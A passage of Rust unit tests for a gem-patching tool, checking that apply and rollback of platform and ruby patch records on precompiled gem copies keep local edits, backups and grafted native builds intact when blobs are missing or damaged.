        assert_eq!(select_installed_variants(&copy.gem_dir, &both).await, [1]);
        let applied = apply_beside(&copy, &own, Some(&ruby), &blobs, false).await;
        assert!(!applied.result.success);
        assert_eq!(
            std::fs::read(copy.gem_dir.join(GRAFTED)).unwrap(),
            b"locally changed"
        );
    }

    #[tokio::test]
    async fn a_local_binary_edit_survives_platform_apply_and_rollback() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, patched) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let legacy =
            copy_with_a_build_over_the_records_binary(&tmp.path().join("legacy"), &own, &patched);
        for (copy, source) in [(&copy, Some(&ruby)), (&legacy, None)] {
            let binary = copy.gem_dir.join(GRAFTED);
            std::fs::write(&binary, b"local edit").unwrap();
            if let Some(files) = source {
                let mut shifted = own.clone();
                shifted.get_mut("ext/a/a.c").unwrap().after_hash =
                    compute_git_sha256_from_bytes(b"int a = 2;");
                let both = [(RUBY_PURL, files), (OWN_PURL, &shifted)];
                let selected =
                    crate::patch::apply::select_installed_variants(&copy.gem_dir, &both).await;
                assert_eq!(selected, [1]);
            }
            let result = apply_beside(copy, &own, source, &blobs, false).await;
            assert!(!result.result.success);
            let why = result.result.error.unwrap();
            assert!(
                why.contains("changed locally") && why.contains("Save any local changes"),
                "{why}"
            );
            assert_eq!(std::fs::read(&binary).unwrap(), b"local edit");
            let rolled = rollback_gem_patch(
                crate::utils::repo_root::ReadScope::Workspace,
                OWN_PURL,
                &copy.gem_dir,
                &own,
                &blobs,
                false,
                source.map(|files| RubyRecord::new(RUBY_PURL, files)),
            )
            .await;
            assert!(!rolled.success);
            assert_eq!(std::fs::read(&binary).unwrap(), b"local edit");
            assert!(copy.gem_dir.join(BACKUP_DIR).exists());
        }
    }

    #[tokio::test]
    async fn rollback_under_a_new_platform_fix_restores_the_shared_source() {
        use crate::patch::apply::select_installed_variants;

        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut own, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let source = "ext/a/a.c";
        own.get_mut(source).unwrap().after_hash = compute_git_sha256_from_bytes(b"int a = 2;");
        let both = [(RUBY_PURL, &ruby), (OWN_PURL, &own)];
        assert_eq!(select_installed_variants(&copy.gem_dir, &both).await, [1]);
        let rolled = rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            &own,
            &blobs,
            false,
            Some(RubyRecord::new(RUBY_PURL, &ruby)),
        )
        .await;
        assert!(rolled.success, "{:?}", rolled.error);
        assert_eq!(std::fs::read(copy.gem_dir.join(source)).unwrap(), b"int a;");
        assert_eq!(std::fs::read(copy.gem_dir.join(GRAFTED)).unwrap(), PREBUILT);
        assert_ruby_record_undone(&copy);
    }

    /// A precompiled copy patched through the ruby gem's record, then
    /// given its own platform's record (#2512): the ruby gem's record is
    /// rolled back on the copy, build inputs it added included, and the
    /// platform record is applied whole. A dry run writes nothing and
    /// reports every file the run writes.
    #[tokio::test]
    async fn the_ruby_records_build_is_undone_for_the_platform_record() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        // A project that only ever ran `apply` stores no before blob: none
        // is read for a file both records list, or for a build input the
        // ruby gem's record added.
        for file in ["ext/a/a.c", "patches/0001-base.patch"] {
            std::fs::remove_file(blobs.join(&ruby[file].before_hash)).unwrap();
        }
        // A file of the copy that the ruby gem's record changed and the
        // platform record does not list goes back to what the gem shipped.
        ruby.insert("lib/a.rb".to_string(), ruby_only_file(&copy, &blobs, true));

        let would = apply_beside(&copy, &record, Some(&ruby), &blobs, true).await;
        assert!(would.result.success, "{:?}", would.result.error);
        let mut reported: Vec<&str> = would
            .result
            .files_verified
            .iter()
            .map(|v| v.file.as_str())
            .collect();
        reported.sort();
        assert_eq!(
            reported,
            ["ext/a/a.c", "lib/a/3.3/a.bundle", "lib/a/3.4/a.bundle"]
        );
        assert_build_kept(&copy);
        assert!(copy.gem_dir.join("patches/0100-new.patch").exists());

        let applied = apply_beside(&copy, &record, Some(&ruby), &blobs, false).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        for (file, after) in &patched {
            assert_eq!(
                &std::fs::read(copy.gem_dir.join(file)).unwrap(),
                after,
                "{file}"
            );
        }
        assert_ruby_record_undone(&copy);
        assert_eq!(std::fs::read(copy.gem_dir.join("lib/a.rb")).unwrap(), b"rb");
        // A second run has nothing to undo and nothing to write.
        let again = apply_beside(&copy, &record, Some(&ruby), &blobs, false).await;
        assert!(again.result.success, "{:?}", again.result.error);
        assert!(again.result.files_patched.is_empty());
    }

    #[tokio::test]
    async fn damaged_blobs_keep_the_source_build_and_call_for_repair() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, _) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let original = ruby_only_file(&copy, &blobs, true);
        let before = original.before_hash.clone();
        ruby.insert("lib/a.rb".to_owned(), original);
        let source = RubyRecord::new(RUBY_PURL, &ruby);
        for (hash, kind) in [
            (&before, "original blob"),
            (&own[GRAFTED].after_hash, "platform"),
        ] {
            let path = blobs.join(hash);
            let good = std::fs::read(&path).unwrap();
            std::fs::write(&path, b"damaged").unwrap();
            let needed = source
                .missing_before_blobs(&copy.gem_dir, OWN_PURL, &own, &blobs, UndoFor::Apply)
                .await;
            if hash == &before {
                assert_eq!(needed, [before.clone()]);
            } else {
                assert!(needed.is_empty());
            }
            for dry_run in [true, false] {
                let applied = apply_beside(&copy, &own, Some(&ruby), &blobs, dry_run).await;
                assert!(!applied.result.success);
                let error = applied.result.error.unwrap();
                assert!(error.contains(kind), "{error}");
                assert!(error.contains("socket-patch repair"), "{error}");
                assert!(!error.contains("pristine"), "{error}");
                assert_build_kept(&copy);
                assert_eq!(
                    std::fs::read(copy.gem_dir.join("lib/a.rb")).unwrap(),
                    b"rb, patched"
                );
            }
            std::fs::write(path, good).unwrap();
        }
    }

    /// Nothing is undone unless the build is the ruby gem's record's and
    /// the platform record then applies: the copy keeps the build that
    /// runs the patched source, and the failure names what puts it right.
    #[tokio::test]
    async fn a_build_that_cannot_be_undone_for_the_platform_record_is_kept() {
        let tmp = tempfile::tempdir().unwrap();
        let entry_of = |before: &[u8], after: &[u8]| PatchFileInfo {
            before_hash: compute_git_sha256_from_bytes(before),
            after_hash: compute_git_sha256_from_bytes(after),
            mode: None,
        };
        type Change = fn(
            &GemCopy,
            &Path,
            &mut HashMap<String, PatchFileInfo>,
            &mut HashMap<String, PatchFileInfo>,
        );
        let cases: [(&str, Change); 5] = [
            ("the manifest holds no ruby record", |_, _, _, _| {}),
            (
                "the build was made for another patch of the ruby gem",
                |_, _, _, ruby| {
                    ruby.get_mut("ext/a/a.c").unwrap().after_hash = "c".repeat(64);
                },
            ),
            (
                "the before blob of a file only the ruby record changed is gone",
                |copy, blobs, _, ruby| {
                    ruby.insert("lib/a.rb".to_string(), ruby_only_file(copy, blobs, false));
                },
            ),
            (
                "a patched blob of the platform record is gone",
                |_, blobs, own, _| {
                    std::fs::remove_file(blobs.join(&own["lib/a/3.3/a.bundle"].after_hash))
                        .unwrap();
                },
            ),
            (
                "the platform record is for another source",
                |_, _, own, _| {
                    let other = PatchFileInfo {
                        before_hash: "d".repeat(64),
                        after_hash: "e".repeat(64),
                        mode: None,
                    };
                    own.insert("ext/a/a.c".to_string(), other);
                },
            ),
        ];
        for (idx, (case, change)) in cases.into_iter().enumerate() {
            let dir = tmp.path().join(idx.to_string());
            let blobs = dir.join("blobs");
            let (mut record, _) = own_build_record(&blobs);
            let mut ruby = ruby_build_record(&blobs);
            let copy = copy_built_for_the_ruby_record(&dir, &ruby);
            change(&copy, &blobs, &mut record, &mut ruby);
            let ruby = (idx != 0).then_some(&ruby);

            for dry_run in [true, false] {
                let applied = apply_beside(&copy, &record, ruby, &blobs, dry_run).await;
                assert!(!applied.result.success, "{case}, dry run {dry_run}");
                let error = applied.result.error.unwrap_or_default();
                // The remedy is named when the file that failed is the
                // one under the build, as in the first three cases.
                assert_eq!(
                    error.contains("`bundle pristine a`"),
                    error.contains(GRAFTED),
                    "{case}: {error}"
                );
                assert!(idx > 2 || error.contains(GRAFTED), "{case}: {error}");
                assert_build_kept(&copy);
                assert_eq!(
                    std::fs::read(copy.gem_dir.join("patches/0001-base.patch")).unwrap(),
                    b"base, fixed",
                    "{case}"
                );
            }
            // `rollback` reads no patched blob: that copy rolls back.
            if idx == 3 {
                continue;
            }
            let rolled = rollback_gem_patch(
                crate::utils::repo_root::ReadScope::Workspace,
                OWN_PURL,
                &copy.gem_dir,
                &record,
                &blobs,
                false,
                ruby.map(|files| RubyRecord::new(RUBY_PURL, files)),
            )
            .await;
            assert!(!rolled.success, "{case}: rollback");
            assert_build_kept(&copy);
        }
        // The binary the build replaced is not the one the platform record
        // was written for: its rollback leaves the build alone.
        let dir = tmp.path().join("other-binary");
        let blobs = dir.join("blobs");
        let (mut record, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(&dir, &ruby);
        record.insert(
            GRAFTED.to_string(),
            entry_of(b"another prebuilt", b"the patch's 3.4"),
        );
        let rolled = rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            &record,
            &blobs,
            false,
            Some(RubyRecord::new(RUBY_PURL, &ruby)),
        )
        .await;
        assert!(!rolled.success);
        assert_build_kept(&copy);
    }

    /// A build input the ruby gem's record added that the platform record
    /// lists too is removed by the rollback, as the build's backup says,
    /// though the undo drops that backup first: no before blob is read for
    /// it.
    #[tokio::test]
    async fn rollback_removes_an_added_build_input_both_records_list() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut record, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let shared = "patches/0001-base.patch";
        record.insert(shared.to_string(), ruby[shared].clone());
        std::fs::remove_file(blobs.join(&ruby[shared].before_hash)).unwrap();
        let rolled = rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            &record,
            &blobs,
            false,
            Some(RubyRecord::new(RUBY_PURL, &ruby)),
        )
        .await;
        assert!(rolled.success, "{:?}", rolled.error);
        assert_ruby_record_undone(&copy);
    }

    /// `rollback` of the platform record takes the same step: the ruby
    /// gem's record is undone on the copy, which is then as the gem
    /// shipped it. A dry run writes nothing.
    #[tokio::test]
    async fn rollback_undoes_the_ruby_records_build_first() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let roll = |dry_run: bool| {
            rollback_gem_patch(
                crate::utils::repo_root::ReadScope::Workspace,
                OWN_PURL,
                &copy.gem_dir,
                &record,
                &blobs,
                dry_run,
                Some(RubyRecord::new(RUBY_PURL, &ruby)),
            )
        };
        let would = roll(true).await;
        assert!(would.success, "{:?}", would.error);
        assert_eq!(would.files_verified.len(), record.len());
        assert_build_kept(&copy);

        let rolled = roll(false).await;
        assert!(rolled.success, "{:?}", rolled.error);
        let mut restored = rolled.files_rolled_back.clone();
        restored.sort();
        assert_eq!(restored, ["ext/a/a.c", GRAFTED]);
        assert_ruby_record_undone(&copy);
        assert_eq!(
            std::fs::read(copy.gem_dir.join("ext/a/a.c")).unwrap(),
            b"int a;"
        );
        for minor in ["3.3", "3.4"] {
            assert_eq!(
                std::fs::read(copy.gem_dir.join("lib/a").join(minor).join("a.bundle")).unwrap(),
                PREBUILT,
                "{minor}"
            );
        }
    }

    const GRAFTED: &str = "lib/a/3.4/a.bundle";

    /// The grafted build, its marker and its backup are all still there.
    fn assert_build_kept(copy: &GemCopy) {
        assert_eq!(
            std::fs::read(copy.gem_dir.join(GRAFTED)).unwrap(),
            b"built by 3.4"
        );
        assert!(copy.gem_dir.join(MARKER_FILE).exists());
        assert!(copy.gem_dir.join(BACKUP_DIR).join(BACKUP_INFO).exists());
    }

    /// A copy the backup does not put right keeps the build over the
    /// record's binary, which runs the patched source: `apply` fails as it
    /// did and changes nothing. That is a copy where another file of the
    /// record holds neither content (a source edited by hand), where one
    /// the record replaces is gone, where a blob the record writes is
    /// missing or damaged, where the backup holds content the record does
    /// not know (for the replaced binary or any other file it would write)
    /// or a file that is not the record's, or where the backup lists files
    /// the patch added to the copy.
    #[tokio::test]
    async fn a_build_is_kept_when_the_backup_would_not_make_the_record_apply() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let stuck = |name: &str| {
            copy_with_a_build_over_the_records_binary(&tmp.path().join(name), &record, &patched)
        };

        let edited = stuck("edited");
        std::fs::write(edited.gem_dir.join("ext/a/a.c"), b"int a = 2; /* mine */").unwrap();
        assert!(
            !apply_offline(&edited, OWN_PURL, &record, &blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&edited);
        assert!(
            replaced_build_files(&edited.gem_dir, OWN_PURL, &record, &blobs)
                .await
                .is_empty()
        );
        assert_eq!(
            put_back_replaced_build(&edited.gem_dir, OWN_PURL, &record, &blobs).await,
            Ok(false)
        );
        assert_build_kept(&edited);

        let missing = stuck("missing");
        std::fs::remove_file(missing.gem_dir.join("ext/a/a.c")).unwrap();
        assert!(
            !apply_offline(&missing, OWN_PURL, &record, &blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&missing);
        assert!(
            replaced_build_files(&missing.gem_dir, OWN_PURL, &record, &blobs)
                .await
                .is_empty()
        );

        let no_blob = stuck("no-blob");
        let other_blobs = tmp.path().join("other-blobs");
        std::fs::create_dir_all(&other_blobs).unwrap();
        for (file, entry) in &record {
            if file != GRAFTED {
                std::fs::copy(
                    blobs.join(&entry.after_hash),
                    other_blobs.join(&entry.after_hash),
                )
                .unwrap();
            }
        }
        assert!(
            !apply_offline(&no_blob, OWN_PURL, &record, &other_blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&no_blob);

        // The blob is there, cut short: the write would fail after the
        // build was gone.
        let cut_blob = stuck("cut-blob");
        std::fs::write(
            other_blobs.join(&record[GRAFTED].after_hash),
            b"the patch's",
        )
        .unwrap();
        assert!(
            !apply_offline(&cut_blob, OWN_PURL, &record, &other_blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&cut_blob);

        // The backup also holds another binary of the record, with content
        // the record does not know: putting the backup back would write it
        // over a file that holds the patch's.
        let second = stuck("second-file");
        let backup = second.gem_dir.join(BACKUP_DIR);
        let mut info = read_backup_info(&backup).unwrap();
        info.lib_files.push("lib/a/3.3/a.bundle".to_string());
        write_backup_info(&backup, &info).unwrap();
        std::fs::create_dir_all(backup.join("lib/lib/a/3.3")).unwrap();
        std::fs::write(backup.join("lib/lib/a/3.3/a.bundle"), b"something else").unwrap();
        assert!(replaced_binaries(&second, &record)
            .await
            .unwrap()
            .is_empty());
        assert!(
            !apply_offline(&second, OWN_PURL, &record, &blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&second);
        assert_eq!(
            std::fs::read(second.gem_dir.join("lib/a/3.3/a.bundle")).unwrap(),
            b"the patch's 3.3"
        );

        // The backup also holds a file the record does not write.
        let foreign = stuck("foreign-file");
        let backup = foreign.gem_dir.join(BACKUP_DIR);
        let mut info = read_backup_info(&backup).unwrap();
        info.lib_files.push("lib/a/other.bundle".to_string());
        write_backup_info(&backup, &info).unwrap();
        assert!(replaced_binaries(&foreign, &record)
            .await
            .unwrap()
            .is_empty());
        assert_build_kept(&foreign);

        let other_backup = stuck("other-backup");
        std::fs::write(
            other_backup
                .gem_dir
                .join(BACKUP_DIR)
                .join("lib")
                .join(GRAFTED),
            b"not the prebuilt binary",
        )
        .unwrap();
        assert!(replaced_binaries(&other_backup, &record)
            .await
            .unwrap()
            .is_empty());
        assert!(
            !apply_offline(&other_backup, OWN_PURL, &record, &blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&other_backup);

        let added = stuck("added");
        let backup = added.gem_dir.join(BACKUP_DIR);
        let mut info = read_backup_info(&backup).unwrap();
        info.absent_files = vec!["ext/a/a.c".to_string()];
        write_backup_info(&backup, &info).unwrap();
        assert!(replaced_binaries(&added, &record).await.unwrap().is_empty());
        assert!(
            !apply_offline(&added, OWN_PURL, &record, &blobs)
                .await
                .result
                .success
        );
        assert_build_kept(&added);
    }

    /// A platform record that leaves out the binary of a Ruby the copy
    /// ships one for is handled as 5.2.0 handled every platform record:
    /// its source is a build input, so `apply` builds for the Ruby that
    /// runs it (this run cannot, and says so) and never reports the copy
    /// patched on its files alone. A build 5.2.0 put over a binary of such
    /// a record is not undone either.
    #[tokio::test]
    async fn a_record_that_leaves_out_a_rubys_binary_is_built_as_before() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let mut one_ruby = record.clone();
        one_ruby.remove("lib/a/3.3/a.bundle").unwrap();

        let copy = precompiled_gem(&tmp.path().join("clean"));
        let gem = InstalledGem::at(&copy.gem_dir).await;
        assert_eq!(gem.scope(OWN_PURL, &one_ruby).inputs, ["ext/a/a.c"]);
        let applied = apply_offline(&copy, OWN_PURL, &one_ruby, &blobs).await;
        assert!(!applied.result.success);
        assert_eq!(
            applied.warning.map(|(code, _)| code).as_deref(),
            Some(UNSUPPORTED_CODE)
        );
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/3.4/a.bundle")).unwrap(),
            PREBUILT,
            "nothing was written"
        );
        assert_eq!(
            gem.verify_native_build(OWN_PURL, &one_ruby).await,
            Err(NOT_REBUILT_REASON.to_string())
        );

        let stuck =
            copy_with_a_build_over_the_records_binary(&tmp.path().join("stuck"), &record, &patched);
        assert!(
            replaced_build_files(&stuck.gem_dir, OWN_PURL, &one_ruby, &blobs)
                .await
                .is_empty()
        );
        assert_eq!(
            put_back_replaced_build(&stuck.gem_dir, OWN_PURL, &one_ruby, &blobs).await,
            Ok(false)
        );
        assert_build_kept(&stuck);
    }

    /// A dry run puts nothing back and says what the run does: the copy is
    /// left as it was, and the result is the success `apply` then has.
    #[tokio::test]
    async fn a_dry_run_over_a_replaced_binary_reports_what_apply_does() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let copy = copy_with_a_build_over_the_records_binary(tmp.path(), &record, &patched);
        let would = apply_offline_with(
            &copy,
            OWN_PURL,
            &record,
            &blobs,
            true,
            MismatchPolicy::Strict,
        )
        .await;
        assert!(would.result.success, "{:?}", would.result.error);
        // The run has that binary to write: the copy is not reported as
        // already patched.
        let ready: Vec<&str> = would
            .result
            .files_verified
            .iter()
            .filter(|v| v.status == crate::patch::apply::VerifyStatus::Ready)
            .map(|v| v.file.as_str())
            .collect();
        assert_eq!(ready, [GRAFTED]);
        assert_eq!(would.result.files_verified.len(), record.len());
        // Nor as a file whose content matched nothing and is overwritten.
        assert!(would
            .result
            .files_verified
            .iter()
            .all(|v| v.expected_hash.is_none()));
        assert_build_kept(&copy);
        assert_eq!(
            replaced_build_files(&copy.gem_dir, OWN_PURL, &record, &blobs).await,
            [GRAFTED]
        );
        assert_build_kept(&copy);
        let applied = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
    }

    /// `rollback` of `record` under `purl` on `copy`, as the command runs
    /// it for a gem's files.
    async fn rollback_record(
        copy: &GemCopy,
        record: &HashMap<String, PatchFileInfo>,
        blobs: &Path,
        dry_run: bool,
    ) -> crate::patch::rollback::RollbackResult {
        rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            record,
            blobs,
            dry_run,
            None,
        )
        .await
    }

    /// Putting the build back drops its backup, so `rollback` does it only
    /// when it can then restore every file: each before blob it reads is
    /// stored and holds the content the record names. A blob that is
    /// missing or cut short keeps the build, its marker and its backup,
    /// and the rollback fails with nothing changed.
    #[tokio::test]
    async fn rollback_keeps_the_build_when_a_before_blob_is_not_whole() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let source_before = record["ext/a/a.c"].before_hash.clone();
        let stuck = |name: &str| {
            copy_with_a_build_over_the_records_binary(&tmp.path().join(name), &record, &patched)
        };
        let blobs_but = |name: &str, cut: Option<&[u8]>| {
            let dir = tmp.path().join(name);
            std::fs::create_dir_all(&dir).unwrap();
            for entry in std::fs::read_dir(&blobs).unwrap() {
                let entry = entry.unwrap();
                std::fs::copy(entry.path(), dir.join(entry.file_name())).unwrap();
            }
            match cut {
                Some(bytes) => std::fs::write(dir.join(&source_before), bytes).unwrap(),
                None => std::fs::remove_file(dir.join(&source_before)).unwrap(),
            }
            dir
        };

        for (name, cut) in [("missing", None), ("cut", Some(&b"int"[..]))] {
            let other_blobs = blobs_but(&format!("{name}-blobs"), cut);
            let copy = stuck(name);
            assert!(
                replaced_build_files(&copy.gem_dir, OWN_PURL, &record, &other_blobs)
                    .await
                    .is_empty(),
                "{name}"
            );
            assert_eq!(
                put_back_replaced_build(&copy.gem_dir, OWN_PURL, &record, &other_blobs).await,
                Ok(false),
                "{name}"
            );
            assert_build_kept(&copy);
            let rolled = rollback_record(&copy, &record, &other_blobs, false).await;
            assert!(!rolled.success, "{name}");
            assert_build_kept(&copy);
            assert_eq!(
                std::fs::read(copy.gem_dir.join("ext/a/a.c")).unwrap(),
                b"int a = 1;",
                "{name}"
            );
        }

        // With every blob whole the build is put back and the copy rolled
        // back.
        let copy = stuck("whole");
        let rolled = rollback_record(&copy, &record, &blobs, false).await;
        assert!(rolled.success, "{:?}", rolled.error);
        assert_eq!(std::fs::read(copy.gem_dir.join(GRAFTED)).unwrap(), PREBUILT);
        assert_eq!(
            std::fs::read(copy.gem_dir.join("ext/a/a.c")).unwrap(),
            b"int a;"
        );
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
    }

    /// `rollback --dry-run` reports the binary the run puts back from the
    /// build's backup as a file to restore, even when every other file of
    /// the record already holds its original content: the run changes that
    /// binary, so the dry run does not report a copy with nothing to do.
    #[tokio::test]
    async fn a_dry_run_rollback_reports_the_binary_it_puts_back() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let copy = copy_with_a_build_over_the_records_binary(tmp.path(), &record, &patched);
        std::fs::write(copy.gem_dir.join("ext/a/a.c"), b"int a;").unwrap();
        std::fs::write(copy.gem_dir.join("lib/a/3.3/a.bundle"), PREBUILT).unwrap();

        let would = rollback_record(&copy, &record, &blobs, true).await;
        assert!(would.success, "{:?}", would.error);
        let ready: Vec<&str> = would
            .files_verified
            .iter()
            .filter(|v| v.status == crate::patch::rollback::VerifyRollbackStatus::Ready)
            .map(|v| v.file.as_str())
            .collect();
        assert_eq!(ready, [GRAFTED]);
        assert_eq!(would.files_verified.len(), record.len());
        assert_build_kept(&copy);

        let rolled = rollback_record(&copy, &record, &blobs, false).await;
        assert!(rolled.success, "{:?}", rolled.error);
        assert_eq!(std::fs::read(copy.gem_dir.join(GRAFTED)).unwrap(), PREBUILT);
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
    }

    /// What a gem ships for other Rubies that cannot be read is not a gem
    /// that ships no other Ruby: a record whose binary sits in such a dir
    /// is not taken to cover every Ruby, and is built as before.
    #[cfg(unix)]
    #[test]
    fn an_unreadable_library_dir_does_not_cover_every_ruby() {
        let tmp = tempfile::tempdir().unwrap();
        let record: HashMap<String, PatchFileInfo> =
            [("lib/a/3.4/a.so".to_string(), info(&"c".repeat(64)))].into();
        // No such dir: nothing else is shipped.
        assert!(covers_every_ruby(tmp.path(), &record));
        // A dir that cannot be read (here a link to itself, which no read
        // gets through, as root included).
        std::fs::create_dir_all(tmp.path().join("lib")).unwrap();
        std::os::unix::fs::symlink("a", tmp.path().join("lib/a")).unwrap();
        assert!(prebuilt_siblings_checked(tmp.path(), "lib/a/3.4/a.so").is_err());
        assert!(!covers_every_ruby(tmp.path(), &record));
    }

    /// The patch was published again since: the copy holds the earlier
    /// patch's files, and a build over one of its binaries. Under the
    /// policy that overwrites content a Socket patch wrote, the record
    /// applies once the replaced binary is back, so it is put back. Under
    /// the strict policy the earlier patch's files are a mismatch, and the
    /// build is kept.
    #[tokio::test]
    async fn a_build_over_an_earlier_patchs_binary_is_put_back_for_the_new_patch() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (earlier, earlier_patched) = own_build_record(&blobs);
        let copy =
            copy_with_a_build_over_the_records_binary(tmp.path(), &earlier, &earlier_patched);
        // The new patch of the same gem: other bytes for every file.
        let mut record = earlier.clone();
        let mut patched = Vec::new();
        for (file, _) in &earlier_patched {
            let after = format!("{file} of the new patch").into_bytes();
            let entry = record.get_mut(*file).unwrap();
            entry.after_hash = compute_git_sha256_from_bytes(&after);
            std::fs::write(blobs.join(&entry.after_hash), &after).unwrap();
            patched.push((*file, after));
        }
        let strict = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(!strict.result.success);
        assert_build_kept(&copy);

        let applied = apply_offline_with(
            &copy,
            OWN_PURL,
            &record,
            &blobs,
            false,
            MismatchPolicy::SocketContent,
        )
        .await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        for (file, after) in &patched {
            assert_eq!(
                &std::fs::read(copy.gem_dir.join(file)).unwrap(),
                after,
                "{file}"
            );
        }
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
    }

    /// What an earlier graft left on a copy the record then applies to
    /// whole is dropped: a backup with no build over it (the run stopped
    /// before the graft), and a build the run was told to overwrite. A
    /// backup that holds any file the record did not write is kept.
    #[tokio::test]
    async fn leftovers_of_an_earlier_graft_go_once_the_record_is_applied_whole() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);

        // Backed up, the record's files written, never grafted.
        let copy = precompiled_gem(&tmp.path().join("never-grafted"));
        let staged = staged_build(&tmp.path().join("stage"), &["a/a.bundle"], b"built by 3.4");
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        assert!(back_up_prebuilt(&copy, &grafts, &[]).unwrap());
        let applied = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());

        // A hand edit beside the build, and a run told to overwrite it.
        let forced = copy_with_a_build_over_the_records_binary(
            &tmp.path().join("forced"),
            &record,
            &patched,
        );
        std::fs::write(forced.gem_dir.join("ext/a/a.c"), b"int a = 2; /* mine */").unwrap();
        let applied = apply_offline_with(
            &forced,
            OWN_PURL,
            &record,
            &blobs,
            false,
            MismatchPolicy::Warn,
        )
        .await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        for (file, after) in &patched {
            assert_eq!(
                &std::fs::read(forced.gem_dir.join(file)).unwrap(),
                after,
                "{file}"
            );
        }
        assert!(!forced.gem_dir.join(MARKER_FILE).exists());
        assert!(!forced.gem_dir.join(BACKUP_DIR).exists());

        // A backup that also holds a file the record does not write.
        let kept = precompiled_gem(&tmp.path().join("kept"));
        assert!(back_up_prebuilt(
            &kept,
            &plan_graft(&kept, &probe_for(&kept, "3.4.10"), &staged).unwrap(),
            &[]
        )
        .unwrap());
        let backup = kept.gem_dir.join(BACKUP_DIR);
        let mut info = read_backup_info(&backup).unwrap();
        info.lib_files.push("lib/a/other.bundle".to_string());
        write_backup_info(&backup, &info).unwrap();
        let applied = apply_offline(&kept, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert!(backup.join(BACKUP_INFO).exists());

        // A marker that is there and cannot be read keeps its backup:
        // `rollback` restores the pair, and refuses a marker left alone.
        let unread = precompiled_gem(&tmp.path().join("unread"));
        assert!(back_up_prebuilt(
            &unread,
            &plan_graft(&unread, &probe_for(&unread, "3.4.10"), &staged).unwrap(),
            &[]
        )
        .unwrap());
        std::fs::write(unread.gem_dir.join(MARKER_FILE), b"{ not a marker").unwrap();
        let applied = apply_offline(&unread, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert!(unread.gem_dir.join(BACKUP_DIR).join(BACKUP_INFO).exists());
        assert!(unread.gem_dir.join(MARKER_FILE).exists());
    }

    /// A copy built from these sources starts no Ruby on the next `apply`,
    /// with one exception: a grafted copy whose gem ships a binary for
    /// another Ruby that may be sharing its gem home. A home laid out for
    /// the Ruby already grafted is shared with no other.
    #[test]
    fn a_ruby_is_asked_only_when_another_may_share_the_home() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("gems-home");
        let copy = precompiled_gem(&home);
        let after = "c".repeat(64);
        let record: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&after))].into();
        let scope = NativeScope {
            inputs: vec!["ext/a/a.c".into()],
            precompiled: Some("arm64-darwin".into()),
            ..NativeScope::default()
        };
